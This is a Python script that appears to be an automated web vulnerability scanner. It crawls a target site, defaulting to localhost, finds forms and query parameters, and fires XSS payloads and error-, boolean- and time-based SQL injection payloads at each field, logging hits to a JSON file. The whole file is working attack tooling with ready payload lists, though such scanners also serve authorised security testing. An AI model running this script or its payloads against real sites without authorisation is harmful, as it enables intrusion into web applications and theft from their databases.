#!/usr/bin/env python3
import argparse
import json
import re
import time
from html.parser import HTMLParser
from urllib.parse import parse_qs, urljoin, urlparse

import requests

XSS_PAYLOADS = ["<script>alert(7331)</script>", "\"><img src=x onerror=alert(7331)>", "<svg/onload=alert(7331)>"]
SQLI_ERROR_PAYLOADS = ["'", "\"", "1'--", "1 AND 1=CONVERT(int,'a')"]
SQLI_BOOL = ("1 AND 1=1", "1 AND 1=2")
SQLI_TIME = "1 AND 1=(SELECT 1 FROM (SELECT SLEEP(3))x)"
SQL_ERR = re.compile(r"(sql syntax|sqlite3?\.|OperationalError|ORA-\d+|pg_query|SQLSTATE|unclosed quotation|mysql_)", re.I)


class Parser(HTMLParser):
    def __init__(self):
        super().__init__(); self.links, self.forms, self._form = set(), [], None
    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "a" and a.get("href"): self.links.add(a["href"])
        elif tag == "form": self._form = {"action": a.get("action", ""), "method": a.get("method", "get").lower(), "inputs": []}
        elif tag in ("input", "textarea", "select") and self._form is not None and a.get("name"):
            self._form["inputs"].append(a["name"])
    def handle_endtag(self, tag):
        if tag == "form" and self._form: self.forms.append(self._form); self._form = None


class Tester:
    def __init__(self, base, max_pages=30):
        self.base, self.host, self.max = base, urlparse(base).netloc, max_pages
        self.s = requests.Session(); self.findings = []; self.targets = []

    def crawl(self):
        todo, seen = [self.base], set()
        while todo and len(seen) < self.max:
            url = todo.pop(0).split("#")[0]
            if url in seen: continue
            seen.add(url)
            try: r = self.s.get(url, timeout=5)
            except requests.RequestException: continue
            p = Parser(); p.feed(r.text)
            q = parse_qs(urlparse(url).query)
            if q: self.targets.append({"url": url.split("?")[0], "method": "get", "inputs": list(q)})
            for f in p.forms:
                self.targets.append({"url": urljoin(url, f["action"]) or url, "method": f["method"], "inputs": f["inputs"]})
            for l in p.links:
                full = urljoin(url, l)
                if urlparse(full).netloc == self.host: todo.append(full)
        uniq = {(t["url"], t["method"], tuple(t["inputs"])): t for t in self.targets}
        self.targets = list(uniq.values())
        print(f"[crawl] {len(seen)} pages, {len(self.targets)} injectable forms/parameter sets")

    def send(self, t, field, value):
        data = {i: ("test" if i != field else value) for i in t["inputs"]}
        start = time.time()
        r = (self.s.post(t["url"], data=data, timeout=10) if t["method"] == "post" else self.s.get(t["url"], params=data, timeout=10))
        return r, time.time() - start

    def add(self, kind, t, field, payload, evidence):
        f = {"type": kind, "url": t["url"], "method": t["method"].upper(), "param": field, "payload": payload, "evidence": evidence}
        self.findings.append(f); print(f"[VULN] {kind:<16} {f['method']} {t['url']} param={field} payload={payload!r}")

    def test(self):
        for t in self.targets:
            for field in t["inputs"]:
                for p in XSS_PAYLOADS:
                    r, _ = self.send(t, field, p)
                    if p in r.text: self.add("Reflected XSS", t, field, p, "payload reflected unencoded"); break
                for p in SQLI_ERROR_PAYLOADS:
                    r, _ = self.send(t, field, p)
                    if m := SQL_ERR.search(r.text): self.add("SQLi (error)", t, field, p, m.group(0)); break
                else:
                    a, _ = self.send(t, field, SQLI_BOOL[0]); b, _ = self.send(t, field, SQLI_BOOL[1])
                    if a.status_code == b.status_code == 200 and abs(len(a.text) - len(b.text)) > 5:
                        self.add("SQLi (boolean)", t, field, SQLI_BOOL, f"len {len(a.text)} vs {len(b.text)}")
                    _, dt = self.send(t, field, SQLI_TIME)
                    if dt > 2.8: self.add("SQLi (time-based)", t, field, SQLI_TIME, f"{dt:.1f}s delay")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="Automated XSS / SQLi tester")
    ap.add_argument("url", nargs="?", default="http://127.0.0.1:5032"); ap.add_argument("-o", "--out", default="findings.json")
    a = ap.parse_args()
    t = Tester(a.url); t.crawl(); t.test()
    json.dump(t.findings, open(a.out, "w"), indent=1)
    print(f"\n{len(t.findings)} vulnerabilities found -> {a.out}")
